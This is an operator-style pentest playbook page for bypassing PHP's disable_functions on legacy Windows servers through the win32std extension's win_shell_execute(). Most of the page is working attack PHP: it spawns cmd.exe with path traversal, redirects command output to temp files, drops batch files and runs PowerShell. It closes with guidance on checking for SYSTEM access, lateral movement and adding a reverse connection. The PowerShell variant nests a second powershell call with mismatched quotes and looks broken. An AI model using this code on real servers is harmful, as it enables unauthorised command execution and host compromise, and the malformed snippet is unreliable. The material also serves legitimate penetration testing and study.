# PHP 5.2.3 — Win32std Extension `disable_functions` Bypass (Windows, legacy)

## When to use

Use this only when a Windows PHP target is in scope and you need command execution despite a restrictive `disable_functions` list, **and** the target loads the `win32std` PECL extension that still exports `win_shell_execute()`.

Do **not** use this when:

- The target is Linux/BSD — the primitive is Windows-only.
- The PHP branch is modern (PHP 7/8) and the installed `win32std` is a community fork — many forks dropped `win_shell_execute()`.
- The only thing you found was the string `win32std` in a banner — presence of the extension does **not** imply RCE.

If `win_shell_execute` is absent, fall back to other `disable_functions` / `open_basedir` bypass routes (parent page) or the legacy Windows `safe_mode` command-path bypass.

## Preconditions checklist

| Requirement | Detail | How to confirm |
|---|---|---|
| OS | Windows (XP-era or server) | Target banner / `PHP_OS` |
| PHP branch | Legacy line where `safe_mode` still existed (5.x, e.g. 5.2.3) | `PHP_VERSION` |
| Extension | `win32std` loaded (`extension=win32std.dll`) | `phpinfo()`, `php -m` |
| Function | `win_shell_execute()` still exported by that build | `function_exists()` / `get_extension_funcs('win32std')` |
| Account | Spawned process must start as the web-server identity (IUSR, apache, LocalSystem, service account) | Post-exec `whoami` / `whoami /all` |
| Reachability | You can upload/serve PHP and read files back through the web server | Confirm via `phpinfo()` reachability first |

The original public PoC was tested on **PHP 5.2.3 / Windows XP SP2** with the historical PECL `win32std` 1.0 beta package (released 2003, now unmaintained). Treat every modern fork as unverified until you confirm the function list yourself.

## Why the bypass works

`disable_functions` only blocks PHP internals named in `php.ini`. A third-party extension helper that reaches the OS layer sits outside that list unless the administrator also removed the extension or blacklisted that specific entry point.

`win_shell_execute()` is documented as a wrapper around normal Windows shell actions:

```
win_shell_execute(string absolute_path [, string action, string args, string dir])
```

It therefore yields a process-spawning primitive even when `system()`, `exec()`, `passthru()`, `shell_exec()`, and `popen()` are all disabled.

## Step 1 — Confirm the extension is really loaded

From a shell on the target (if you have one):

```bash
php -m | grep -i win32std
php -i | grep -i "win32std\|safe_mode\|disable_functions\|open_basedir"
```

From the web side, if you can only execute PHP:

```php
<?php
echo PHP_VERSION, "<br>";
echo PHP_OS, "<br>";
echo 'safe_mode=', ini_get('safe_mode'), "<br>";
echo 'disable_functions=', ini_get('disable_functions'), "<br>";
echo 'open_basedir=', ini_get('open_basedir'), "<br>";
var_dump(extension_loaded('win32std'));
?>
```

## Step 2 — Confirm `win_shell_execute()` is exported

This is the single highest-value check. Skip it and you will burn time on payloads that cannot work.

```php
<?php
var_dump(function_exists('win_shell_execute'));
var_dump(get_extension_funcs('win32std'));
?>
```

Interpretation:

| Observation | Meaning |
|---|---|
| `win_shell_execute` present in `get_extension_funcs('win32std')` | Technique applies — proceed |
| Extension loaded, but only `win_beep`, `win_play_wav`, `win_create_link`, etc. | Fork drift — this page does not apply |
| `extension_loaded('win32std')` false | No primitive; switch to other bypass routes |
| Extension loaded and function present, but call returns false | Process could not start — check account/permissions/path |

The historical PECL package is from 2003 and unmaintained; PHP 7/8 community ports exist and frequently keep only the helper/resource APIs.

## Step 3 — Sanity-check that the normal built-ins are blocked

Confirm the bypass is actually needed and that the built-in path is dead:

```php
<?php
system("cmd.exe");
?>
```

Expected: nothing happens, or a `disable_functions` fatal error. If `system()` *does* work, you do not need this technique.

## Step 4 — Prove process creation

Minimal primitive:

```php
<?php
win_shell_execute("..\\..\\..\\..\\windows\\system32\\cmd.exe");
?>
```

The relative traversal to `cmd.exe` was a convenience for old deployments with different install roots. Once you know the absolute path, pass it directly:

```php
<?php
win_shell_execute("C:\\Windows\\System32\\cmd.exe");
?>
```

## Step 5 — Capture command output

`win_shell_execute()` returns a boolean, not stdout. Redirect output to a file and read it back through PHP.

```php
<?php
$tmp = 'C:\\Windows\\Temp\\out.txt';
win_shell_execute(
    'C:\\Windows\\System32\\cmd.exe',
    'open',
    '/c whoami > "' . $tmp . '" 2>&1',
    'C:\\Windows\\Temp'
);

sleep(1);
echo nl2br(htmlentities(@file_get_contents($tmp)));
?>
```

Adjust `action`/`args`/`dir` to match the extension's actual argument handling — some builds expect the arguments appended to the path rather than passed as a separate field.

## Step 6 — Realistic variants

Drop a one-shot batch file or PowerShell command into a writable directory and exfiltrate via redirection:

```php
<?php
$bat = 'C:\\Windows\\Temp\\t.bat';
file_put_contents($bat, "@echo off\r\nwhoami >> C:\\Windows\\Temp\\o.txt\r\nipconfig >> C:\\Windows\\Temp\\o.txt\r\n");
win_shell_execute($bat, 'open', '', 'C:\\Windows\\Temp');
sleep(2);
echo nl2br(htmlentities(@file_get_contents('C:\\Windows\\Temp\\o.txt')));
?>
```

PowerShell variant:

```php
<?php
$ps = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
$out = 'C:\\Windows\\Temp\\o.txt';
win_shell_execute($ps, 'open', '-NoProfile -Command "' . $ps . ' -NoProfile -Command "Get-Process | Out-File -FilePath ' . $out . '"', 'C:\\Windows\\Temp');
sleep(3);
echo nl2br(htmlentities(@file_get_contents($out)));
?>
```

## Step 7 — Assess impact from the resulting token

The child process runs as the web-server identity. Determine which one:

```bash
whoami
whoami /all
net session
```

| Account | Typical reach |
|---|---|
| `IUSR*` / low-privilege app pool user | Local file read/write in web root and temp; no admin |
| `apache` / `nginx` service account | Same class as above |
| `LocalSystem` | Full local SYSTEM — immediate host compromise |
| Service account with domain rights | Lateral movement toward AD resources |

Because the child is a native Windows process, its file access is bounded by **OS permissions, not by PHP `open_basedir`**. `open_basedir` restrictions apply to PHP's own file functions, not to what `cmd.exe` or PowerShell can read.

## Operator notes

- `system("cmd.exe");` in the original PoC is only the control that demonstrates the built-in function is blocked. The bypass is the following `win_shell_execute()` call.
- Prefer absolute paths to `cmd.exe` when you know them.
- This is a **process execution primitive**, not a file-read primitive; add redirection or a reverse connection for output.
- On modern Windows PHP targets, the productive pivot is usually a different bug class. Example: PHP-CGI on Windows was widely exploited in 2024 via CVE-2024-4577 argument injection, an entirely separate path from this extension trick.
- `safe_mode` was removed in later PHP branches, so treat this technique as historical/lab material unless you confirm an old or custom `win32std` build still exports `win_shell_execute()`.
